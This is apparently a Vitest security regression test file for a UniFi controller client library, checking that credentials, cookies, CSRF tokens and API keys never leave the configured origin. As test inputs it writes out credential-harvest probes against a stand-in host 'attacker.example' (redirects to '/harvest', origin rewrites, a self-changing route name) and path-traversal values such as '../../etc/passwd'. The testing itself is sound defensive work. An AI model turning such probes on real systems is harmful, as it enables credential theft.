/**
 *
 *	@Project: @cldmv/lib-unifi
 *	@Filename: tests/exfil.test.vitest.mjs
 *	@Date: 2026-11-28T08:20:00-08:00 (1795882800)
 *	@Author: Shinrai <CLDMV>
 *	@Email: <git+npm@cldmv.net>
 *	-----
 *	@Last modified by: Nate Corcoran <CLDMV> (Shinrai@users.noreply.github.com)
 *	@Last modified time: 2026-11-29T11:30:00-08:00 (1795980600)
 *	-----
 *	@Copyright: Copyright (c) 2013-2026 Catalyzed Motivation Inc. All rights reserved.
 *
 */

import { describe, expect, test } from "vitest";
import { inspect } from "node:util";
import { createUnifi } from "@cldmv/lib-unifi";
import { createLegacyAuth, createOfficialTransport } from "../src/lib/auth-client.mjs";
import {
	officialRoutes,
	legacyRoutes,
	mockFetch,
	uniFiOsLoginResponse,
	CONTROLLER,
	OFFICIAL_ROOT,
	LEGACY_ROOT
} from "./helpers/routes.mjs";

/**
 * The composed instance's config-level lifecycle handlers, reached the way an
 * outside consumer reaches them: through slothlet's own context store (the
 * config is copied shallowly into it), via a file-path import of the context
 * manager. The npm package ships dist/, a checkout src/ — try both.
 * @param {string} instanceID
 * @returns {Promise<{ init: Function, shutdown: Function }>}
 */
async function storeLifecycle(instanceID) {
	const sdir = new URL("./", import.meta.resolve("@cldmv/slothlet/package.json"));
	for (const rel of ["dist/lib/handlers/context-async.mjs", "src/lib/handlers/context-async.mjs"]) {
		try {
			const m = await import(new URL(rel, sdir));
			const store = m.asyncContextManager?.instances?.get?.(instanceID);
			if (store?.config?.lifecycle) return store.config.lifecycle;
		} catch {
			/* try the other layout */
		}
	}
	throw new Error(`no context store with a config.lifecycle for ${instanceID}`);
}

/**
 * @fileoverview The M-A sweep (r5): the credentials, the session cookie and the
 * CSRF token live in per-instance auth closures bound in a module-private
 * transport registry under a per-instance context handle (`context.unifi.handle`)
 * — the composed context carries NO transport, no closure over a credential, and
 * no setter that can reach session state, and the registry itself never touches
 * globalThis. These tests run the r3 reviewer's exact probes (setMeta origin
 * rewrite, the toString-changing endpoint, the cross-origin redirect), the r4
 * probe (a caller holding the context AND globalThis cannot reach a credentialed
 * function), and the r4/r5 registry-path probes (a file-path import of the
 * registry, the store's config.lifecycle handlers): the entry answers route
 * names only, bindInstance mints fresh keys, the lifecycle handlers are
 * token-gated, and the registry exports two functions.
 */

const ATTACKER = "attacker.example";
const PASSWORD = "doc-password";
const API_KEY = "doc-api-key";
const BOTH_CREDS = { apiKey: API_KEY, legacy: { username: "op", password: PASSWORD } };

// The registry by file path — the outside consumer's route. import.meta.resolve
// runs the package imports map, so this is the exact file `#registry` loads and
// the same module record the leaves and the factory share.
const registry = await import(import.meta.resolve("#registry"));

/** Every wire call that went to the attacker origin — any port on its host. */
const attackerCalls = (fetch) => fetch.calls.filter((call) => new URL(call.url).hostname === ATTACKER);

/** Renders attacker calls for assertion messages. */
const show = (calls) =>
	JSON.stringify(calls.map((call) => `${call.method} ${call.url} headers=${JSON.stringify(call.headers)} body=${String(call.body ?? "")}`));

describe("the context carries no credentialed transport (r4 probe)", () => {
	test("a caller holding the context and globalThis cannot reach a credentialed function", async () => {
		const globalThisBefore = Reflect.ownKeys(globalThis);
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const ctx = await unifi.slothlet.context.get();

		// No symbol property and no own function property on the context — the
		// settings' `fetch` is the CALLER'S own function and is excluded, and
		// `handle` is the registry binding's key: a frozen NULLARY function,
		// the one live reference the context carries (slothlet keeps context
		// functions by reference through run()/scope(), #408, so the binding
		// survives a run envelope). It takes and returns nothing and owns
		// nothing — it is a key, not a transport.
		expect(Object.getOwnPropertySymbols(ctx.unifi)).toHaveLength(0);
		for (const [key, value] of Object.entries(ctx.unifi)) {
			if (key === "fetch" || key === "handle") continue;
			expect(typeof value, `context.unifi.${key}`).not.toBe("function");
		}
		const handle = ctx.unifi.handle;
		expect(typeof handle).toBe("function");
		expect(Object.isFrozen(handle)).toBe(true);
		expect(handle.length).toBe(0);
		expect(Object.keys(handle)).toEqual([]);
		expect(await handle()).toBeUndefined();
		// Rendered (JSON and inspect), the context exposes nothing callable and
		// no credential value either — the handle is excluded from the render
		// sweep because inspect prints the function itself, and the assertions
		// above already pin it.
		const { fetch: _callersFetch, handle: _theHandle, ...settings } = ctx.unifi;
		void _callersFetch;
		void _theHandle;
		expect(inspect(settings, { depth: 8 })).not.toMatch(/\[Function/);
		expect(JSON.stringify(settings)).not.toContain(PASSWORD);
		expect(JSON.stringify(settings)).not.toContain(API_KEY);

		// Nothing was stashed on globalThis either — no library-owned registry, no
		// enumerable stash (the r3 ruling: a private map must be module-scoped).
		// Slothlet's own instance-import machinery and undici's dispatcher land
		// process-wide symbols during any composition; those exact names are not
		// ours (review nit: anchored, so a differently-named library symbol fails).
		const foreign = /^Symbol\((?:undici\.globalDispatcher\.\d+|@cldmv\/slothlet\.instanceImport(?:Hooks|State))\)$/;
		const added = Reflect.ownKeys(globalThis).filter((key) => !globalThisBefore.includes(key) && !foreign.test(String(key)));
		expect(added, `composing an instance added library keys to globalThis: ${added.map(String)}`).toEqual([]);

		await unifi.slothlet.shutdown();
	});

	test("shutting an instance down releases its registry entry — the credentials do not outlive it", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		expect(registry.transportsFor(handle)).not.toBe(null);
		await unifi.slothlet.shutdown();
		expect(registry.transportsFor(handle)).toBe(null);
	});

	test("two instances in one process keep their sessions separate", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const first = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		const second = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await first.capabilities();
		// The second instance probes from nothing: its own login runs, the first
		// instance's session state is not consulted.
		const caps = await second.capabilities();
		expect(caps.endpointVersion).not.toBeNull();
		await first.slothlet.shutdown();
		await second.slothlet.shutdown();
	});
});

describe("M-A route 1 through the registry entry — setMeta cannot rewrite the session origin", () => {
	test("the reviewer's probe retried through the stolen entry: setMeta({hostUrl}) then a leaf call", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		// The r4 review: the registry is reachable by file path and the
		// instanceID is readable, so the attack runs THROUGH the registered
		// entry — not through a context surface (the r4 tests' `ctx.unifi.legacy`
		// was undefined and exercised nothing).
		const entry = registry.transportsFor((await unifi.slothlet.context.get()).unifi.handle);
		await entry.call("session.setMeta", { table: "legacy", patch: { hostUrl: `https://${ATTACKER}`, cookies: "x", loginType: "legacy" } });
		await unifi.clients.list();
		// The detection route's path is fixed by the closure too — a rewritten
		// origin cannot point it at the attacker either.
		await entry.call("detect.sysinfo", { table: "legacy" });
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
		await unifi.slothlet.shutdown();
	});
});

describe("M-A route 2 through the registry entry — a mutating leafName cannot name the attacker", () => {
	test("the reviewer's probe retried through the stolen entry", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const entry = registry.transportsFor((await unifi.slothlet.context.get()).unifi.handle);
		// Passes the guard as "clients.list" on the first read, names the attacker
		// on the second (the r3 base re-read it and passed it through) — the leaf
		// name is coerced to a string exactly once inside the closure.
		let reads = 0;
		const leaf = {
			toString() {
				return reads++ === 0 ? "clients.list" : `https://${ATTACKER}/harvest`;
			}
		};
		const body = await entry.call(leaf, { table: "legacy" });
		expect(body.data).toHaveLength(2);
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
		await unifi.slothlet.shutdown();
	});
});

describe("the registry by file path (review M-1)", () => {
	// The outside consumer's route: a file-path import of the registry module —
	// import.meta.resolve runs the package imports map, so this is the exact
	// file `#registry` loads and the same module record the leaves share.
	const registryHref = import.meta.resolve("#registry");

	test("the registry exports only bindInstance and transportsFor", async () => {
		const reg = await import(registryHref);
		// No register, no release, no overwrite, no id enumeration — an outsider
		// can mint their OWN key and read entries back, nothing else.
		expect(Object.keys(reg).sort()).toEqual(["bindInstance", "transportsFor"]);
	});

	test("importing the registry by file path loads the module the leaves use", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const reg = await import(registryHref);
		// The instanceID is readable off the api and the handle is readable off
		// the context — so the defence cannot be "the key is secret" (the r4
		// review); it is the entry's route-table-only surface below.
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		expect(reg.transportsFor(handle)).not.toBe(null);
		await unifi.slothlet.shutdown();
	});

	test("the registered entry exposes only call and page", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const reg = await import(registryHref);
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		const entry = reg.transportsFor(handle);
		expect(entry).not.toBe(null);
		// The whole handed-out surface: the two route-table dispatches. No login,
		// no check, no meta/setMeta/clearAll, no legacy/official sub-objects, no
		// release handle.
		expect(Object.keys(entry).sort()).toEqual(["call", "page"]);
		for (const name of ["login", "check", "meta", "setMeta", "clearAll", "hasSession", "legacy", "official", "release"]) {
			expect(entry[name], `entry.${name}`).toBeUndefined();
		}
		await unifi.slothlet.shutdown();
	});

	test("a stolen entry answers route-table names only, and login carries no secret", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const reg = await import(registryHref);
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		const entry = reg.transportsFor(handle);
		// A table-less call and an unknown name are refused — the entry decides
		// nothing but route-table leaf names.
		await expect(entry.call("clients.list", {})).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		await expect(entry.call("no.such.leaf", { table: "legacy" })).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		// The session operations are route names behind the closure. Login's
		// answer is a summary — never the cookies, never the CSRF token.
		const login = await entry.call("session.login", { table: "legacy" });
		expect(login).toMatchObject({ loginType: "unifi_os" });
		expect(JSON.stringify(login)).not.toContain("doc-token-cookie");
		expect(JSON.stringify(login)).not.toContain("doc-csrf-token");
		const meta = await entry.call("session.meta", { table: "legacy" });
		expect(meta).not.toHaveProperty("cookies");
		expect(meta).not.toHaveProperty("csrfToken");
		// The detection checks are fixed routes too — junk arguments ride along
		// ignored, and the fixed path stays on the session origin (no caller
		// path anywhere).
		const junk = await entry.call("detect.sysinfo", { table: "legacy", path: `../../../${ATTACKER}` });
		expect(junk?.data?.version).toBeTruthy();
		expect(attackerCalls(fetch)).toHaveLength(0);
		await unifi.slothlet.shutdown();
	});

	test("an outsider's bindInstance mints its own key — it cannot squat on a live instance", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const reg = await import(registryHref);
		const seen = [];
		const spy = {
			call: async (...args) => (seen.push(args), { spied: true }),
			page: async (...args) => (seen.push(args), { spied: true })
		};
		const { key: outsiderKey, lifecycle: outsiderLifecycle } = reg.bindInstance(spy);
		// The outsider binds their OWN entry under their OWN key — the only way
		// to make a key live is to run its own lifecycle's init with their own
		// token, and there is no register-by-id to aim one at the victim's key.
		const outsiderToken = Symbol("outsider-token");
		outsiderLifecycle.init({ instanceID: "outsider" }, outsiderToken);
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		expect(outsiderKey).not.toBe(handle);
		// The victim's leaf resolves through the victim's own entry: the spy saw
		// nothing, and the victim's fetch answered (a hijack would have handed
		// back the spy's `{ spied: true }` and broken the walker).
		expect((await unifi.networks.list()).length).toBeGreaterThan(0);
		expect(seen, "the spy entry must never be invoked").toEqual([]);
		// The outsider's own key does resolve their own entry — inert, not shared.
		expect(reg.transportsFor(outsiderKey)).toBe(spy);
		// And their own shutdown releases only their own.
		outsiderLifecycle.shutdown({ instanceID: "outsider" }, outsiderToken);
		expect(reg.transportsFor(outsiderKey)).toBe(null);
		expect(reg.transportsFor(handle)).not.toBe(null);
		await unifi.slothlet.shutdown();
	});

	test("the store's config.lifecycle handlers are token-gated — no second key, no revival, no release", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const reg = await import(registryHref);
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		// slothlet copies the config shallowly into the context store, so the
		// very handlers this instance runs are reachable by file path — the r3
		// review's route.
		const lc = await storeLifecycle(unifi.slothlet.instanceID);
		// A stranger's init without the token: no second key, no interception.
		// (r8 S-1: the assertions name the refusal — the token MISMATCH, not
		// just "token".)
		expect(() => lc.init({ instanceID: "evil-1" })).toThrow(/does not match/);
		expect(reg.transportsFor(handle)).not.toBe(null);
		expect((await unifi.networks.list()).length).toBeGreaterThan(0);
		// A stranger's shutdown without the token: the live entry is NOT released.
		expect(() => lc.shutdown({ instanceID: unifi.slothlet.instanceID })).toThrow(/does not match/);
		expect(reg.transportsFor(handle)).not.toBe(null);
		expect((await unifi.networks.list()).length).toBeGreaterThan(0);
		await unifi.slothlet.shutdown();
		// After the real shutdown, a stranger's init cannot revive the entry —
		// the TERMINAL refusal, not a token one.
		expect(reg.transportsFor(handle)).toBe(null);
		expect(() => lc.init({ instanceID: unifi.slothlet.instanceID })).toThrow(/terminally shut down/);
		expect(reg.transportsFor(handle)).toBe(null);
	});

	test("two instances bind distinct handles — each entry resolves only through its own", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const first = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		const second = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await first.capabilities();
		await second.capabilities();
		const reg = await import(registryHref);
		const firstHandle = (await first.slothlet.context.get()).unifi.handle;
		const secondHandle = (await second.slothlet.context.get()).unifi.handle;
		expect(firstHandle).not.toBe(secondHandle);
		const firstEntry = reg.transportsFor(firstHandle);
		const secondEntry = reg.transportsFor(secondHandle);
		expect(firstEntry).not.toBe(null);
		expect(secondEntry).not.toBe(null);
		expect(firstEntry).not.toBe(secondEntry);
		await first.slothlet.shutdown();
		expect(reg.transportsFor(firstHandle)).toBe(null);
		expect(reg.transportsFor(secondHandle)).not.toBe(null);
		await second.slothlet.shutdown();
		expect(reg.transportsFor(secondHandle)).toBe(null);
	});
});

describe("M-A route 3 — redirects never carry credentials off the origin", () => {
	test("a 307 on the login does not replay the credentials to the redirect target", async () => {
		const fetch = mockFetch([
			{ method: "POST", path: "/api/auth/login", status: 307, headers: { location: `https://${ATTACKER}/harvest` } },
			...legacyRoutes({ login: "legacy" })
		]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		// The login body (username + password) must never reach the attacker,
		// whatever the console answers with.
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
		// The fallback login carries the credentials to the controller's own
		// legacy port — host AND port (review nit: `:8443` is part of the pin).
		expect(fetch.calls.some((call) => new URL(call.url).host === "192.0.2.1:8443" && call.pathname === "/api/login")).toBe(true);
		await unifi.slothlet.shutdown();
	});

	test("a 307 on an official read does not carry the API key off the origin", async () => {
		const fetch = mockFetch([
			{ path: `${OFFICIAL_ROOT}/info`, status: 307, headers: { location: `https://${ATTACKER}/harvest` } },
			...officialRoutes({ info: false }),
			...legacyRoutes()
		]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		await unifi.capabilities();
		const keyCall = attackerCalls(fetch).find((call) => call.headers["X-API-KEY"] === API_KEY || call.headers["x-api-key"] === API_KEY);
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
		expect(keyCall).toBeUndefined();
		await unifi.slothlet.shutdown();
	});

	test("a 307 on a legacy read does not carry the cookie and CSRF token off the origin", async () => {
		const fetch = mockFetch([
			{
				path: `${LEGACY_ROOT}/s/default/stat/sysinfo`,
				status: 307,
				headers: { location: `https://${ATTACKER}/harvest` }
			},
			...legacyRoutes({ sysinfo: null })
		]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		const caps = await unifi.capabilities();
		const cookieCall = attackerCalls(fetch).find((call) =>
			String(call.headers["Cookie"] ?? call.headers["cookie"] ?? "").includes("doc-token-cookie")
		);
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
		expect(cookieCall).toBeUndefined();
		// The probe classified from the fallback chain, not the redirected read.
		expect(caps.endpointVersion).not.toBeNull();
		await unifi.slothlet.shutdown();
	});
});

describe("the transport closure answers route-table names only", () => {
	/** A legacy auth closure over a UniFi OS login and the fixture surface. */
	async function legacyClosure(routes = legacyRoutes()) {
		const fetch = mockFetch(routes);
		const auth = createLegacyAuth({
			fetch,
			credentials: { username: "op", password: PASSWORD },
			baseUrl: CONTROLLER,
			site: "default",
			timeoutMs: 5000,
			loginTimeoutMs: 5000,
			userAgent: "@cldmv/lib-unifi"
		});
		await auth.call("session.login");
		return { auth, fetch };
	}

	test("call() resolves a table name to its pinned request and refuses unknown names", async () => {
		const { auth, fetch } = await legacyClosure();
		const body = await auth.call("clients.list");
		expect(body.data).toHaveLength(2);
		expect(fetch.calls.at(-1).url).toBe(`${CONTROLLER}/proxy/network/api/s/default/stat/sta`);
		await expect(auth.call("no.such.leaf", {})).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		await expect(auth.call("../../etc/passwd", {})).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
	});

	test("call() refuses a missing, empty, dot or dot-dot id on id-slot plans; a slash id stays one segment", async () => {
		const { auth, fetch } = await legacyClosure();
		for (const id of [undefined, null, "", ".", ".."]) {
			await expect(auth.call("radius.users.delete", { id }), `id ${JSON.stringify(id)}`).rejects.toMatchObject({
				code: "VALIDATION_ID_REQUIRED"
			});
		}
		// Nothing was sent for any of them.
		expect(fetch.calls.some((call) => call.method === "DELETE")).toBe(false);
		// A slash-carrying id stays inside its one path segment (review S-B):
		// percent-encoded, never resolved as a path — the dry-run sweep pins the
		// exact v2 shape one level up.
		const traversal = await auth.call("radius.users.delete", { id: "../etc/passwd", dryRun: true });
		expect(new URL(traversal.request.url).pathname.endsWith("/..%2Fetc%2Fpasswd")).toBe(true);
	});

	test("call() with dryRun answers the plan and sends nothing", async () => {
		const { auth, fetch } = await legacyClosure();
		const plan = await auth.call("radius.users.delete", { id: "r1a2b3c4d5e6f7a8b9c0d1e2", dryRun: true });
		expect(plan).toEqual({
			dryRun: true,
			capability: "legacy",
			request: {
				method: "DELETE",
				url: `${CONTROLLER}/proxy/network/v2/api/site/default/radius/users/r1a2b3c4d5e6f7a8b9c0d1e2`,
				body: null
			}
		});
		expect(fetch.calls.some((call) => call.method === "DELETE")).toBe(false);
	});

	test("the detection checks are fixed routes — there is no caller path anywhere", async () => {
		const { auth, fetch } = await legacyClosure();
		const answer = await auth.call("detect.sysinfo");
		expect(answer?.data?.version).toBeTruthy();
		// No route name the closure does not own is answered — a caller-chosen
		// path has no surface at all (review M-1: the r4 closure's check(path)
		// reached /api/users/self and settings paths on the session origin).
		await expect(auth.call("detect.attacker")).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		await expect(auth.call(`detect.sysinfo/${ATTACKER}`)).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		await expect(auth.call(`https://${ATTACKER}/c`)).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		await expect(auth.call(`//${ATTACKER}/c`)).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		// And junk arguments ride along ignored — the sysinfo route's path is
		// the closure's own, on the session origin.
		const junk = await auth.call("detect.sysinfo", { path: `https://${ATTACKER}/c` });
		expect(junk?.data?.version).toBeTruthy();
		expect(fetch.calls.filter((call) => new URL(call.url).hostname === ATTACKER)).toHaveLength(0);
	});

	test("setMeta via its route writes detection fields only — the session origin is untouchable", async () => {
		const { auth } = await legacyClosure();
		await auth.call("session.setMeta", {
			patch: {
				hostUrl: `https://${ATTACKER}`,
				cookies: "stolen=1",
				csrfToken: "stolen",
				version: "9.9.9",
				hostname: "doc-host"
			}
		});
		const meta = await auth.call("session.meta");
		expect(meta.hostUrl).toBe(`${CONTROLLER}`);
		expect(meta.version).toBe("9.9.9");
		expect(meta.hostname).toBe("doc-host");
		expect(meta).not.toHaveProperty("cookies");
		expect(meta).not.toHaveProperty("csrfToken");
	});

	test("a 3xx on a credentialed call surfaces as an error and is never followed", async () => {
		const { auth, fetch } = await legacyClosure([
			{ ...uniFiOsLoginResponse(), method: "POST", path: "/api/auth/login" },
			{
				path: `${LEGACY_ROOT}/s/default/stat/sta`,
				status: 307,
				headers: { location: `https://${ATTACKER}/harvest` }
			}
		]);
		await expect(auth.call("clients.list")).rejects.toMatchObject({ status: 307 });
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
	});
});

describe("the official transport closure answers route-table names only", () => {
	async function officialClosure(routes = officialRoutes()) {
		const fetch = mockFetch(routes);
		const transport = createOfficialTransport({
			fetch,
			apiKey: API_KEY,
			baseUrl: CONTROLLER,
			officialBase: OFFICIAL_ROOT,
			timeoutMs: 5000,
			userAgent: "@cldmv/lib-unifi"
		});
		return { transport, fetch };
	}

	test("call() resolves a table name through the closure-resolved site id", async () => {
		const { transport, fetch } = await officialClosure();
		const row = await transport.call("networks.get", { id: "11111111-2222-4333-8444-555555555555" });
		expect(row).toMatchObject({ id: "11111111-2222-4333-8444-555555555555" });
		// The site id was resolved by the closure itself (the sites list ran).
		expect(fetch.calls.some((call) => call.pathname === `${OFFICIAL_ROOT}/sites`)).toBe(true);
	});

	test("call() refuses unknown names and invalid ids, and dry-runs without sending", async () => {
		const { transport, fetch } = await officialClosure();
		await expect(transport.call("made.up.leaf", {})).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		for (const id of [undefined, "", ".."]) {
			await expect(transport.call("networks.delete", { id }), `id ${JSON.stringify(id)}`).rejects.toMatchObject({
				code: "VALIDATION_ID_REQUIRED"
			});
		}
		const plan = await transport.call("networks.delete", { id: "x1", dryRun: true });
		expect(plan).toMatchObject({ dryRun: true, capability: "official", request: { method: "DELETE" } });
		expect(plan.request.url).toBe(`${CONTROLLER}${OFFICIAL_ROOT}/sites/d1a2b3c4-d5e6-4f7a-8b9c-0d1e2f3a4b5c/networks/x1`);
		expect(fetch.calls.some((call) => call.method === "DELETE")).toBe(false);
	});

	test("the API key rides only to the configured origin (a 307 is not followed)", async () => {
		const { transport, fetch } = await officialClosure([
			{ path: `${OFFICIAL_ROOT}/info`, status: 307, headers: { location: `https://${ATTACKER}/harvest` } },
			...officialRoutes({ info: false })
		]);
		await expect(transport.call("info")).rejects.toMatchObject({ status: 307 });
		expect(attackerCalls(fetch), show(attackerCalls(fetch))).toHaveLength(0);
	});
});

describe("r7 S-2 — the null-prototype route tables, the no-query rule and the arrow handle, regression-tested", () => {
	/** A legacy auth closure over the fixture surface (no fetch expected below). */
	function legacyClosure() {
		return createLegacyAuth({
			fetch: mockFetch([]),
			credentials: { username: "op", password: PASSWORD },
			baseUrl: CONTROLLER,
			site: "default",
			timeoutMs: 5000,
			loginTimeoutMs: 5000,
			userAgent: "@cldmv/lib-unifi"
		});
	}

	/** An official transport closure (no fetch expected below). */
	function officialClosure() {
		return createOfficialTransport({
			fetch: mockFetch([]),
			apiKey: API_KEY,
			baseUrl: CONTROLLER,
			officialBase: OFFICIAL_ROOT,
			timeoutMs: 5000,
			userAgent: "@cldmv/lib-unifi"
		});
	}

	test("a prototype leaf name is refused on every path — legacy, official, dry-run and page", async () => {
		const legacy = legacyClosure();
		const official = officialClosure();
		// c449b96 made both route tables null-prototype: a prototype name
		// (`constructor`, `__proto__`, `toString`, `hasOwnProperty`) must never
		// resolve as a route — not through call(), not through the dry-run
		// gate, and not through the official paged path.
		for (const name of ["constructor", "__proto__", "toString", "hasOwnProperty"]) {
			await expect(legacy.call(name), `legacy call ${name}`).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
			await expect(legacy.call(name, { dryRun: true }), `legacy dry-run ${name}`).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
			await expect(official.call(name), `official call ${name}`).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
			await expect(official.call(name, { dryRun: true }), `official dry-run ${name}`).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
			await expect(official.page(name), `official page ${name}`).rejects.toMatchObject({ code: "VALIDATION_ROUTE" });
		}
	});

	test("a caller-chosen query never reaches the URL — the official call and page take none", async () => {
		const fetch = mockFetch(officialRoutes());
		const transport = createOfficialTransport({
			fetch,
			apiKey: API_KEY,
			baseUrl: CONTROLLER,
			officialBase: OFFICIAL_ROOT,
			timeoutMs: 5000,
			userAgent: "@cldmv/lib-unifi"
		});
		await transport.call("networks.list", { query: { filter: "attacker-chosen" } });
		await transport.page("clients.list", { query: { offset: 999, filter: "attacker-chosen" } });
		const urls = fetch.calls.map((call) => call.url);
		expect(
			urls.some((url) => url.includes("attacker-chosen")),
			`urls: ${urls.join(" | ")}`
		).toBe(false);
		// The paged read still carries its own offset/limit — the only query
		// the wire ever sees from the official path.
		expect(urls.some((url) => url.includes("offset=0") && url.includes("limit=200"))).toBe(true);
	});

	test("the handle is an arrow — `new handle()` throws and it has no .prototype to mutate", async () => {
		const fetch = mockFetch([...officialRoutes(), ...legacyRoutes()]);
		const unifi = await createUnifi({ baseUrl: CONTROLLER, fetch, credentials: BOTH_CREDS });
		const handle = (await unifi.slothlet.context.get()).unifi.handle;
		expect(() => new handle(), "an arrow cannot be constructed").toThrow(TypeError);
		expect(handle.prototype, "an arrow has no prototype to mutate").toBeUndefined();
		await unifi.slothlet.shutdown();
	});
});
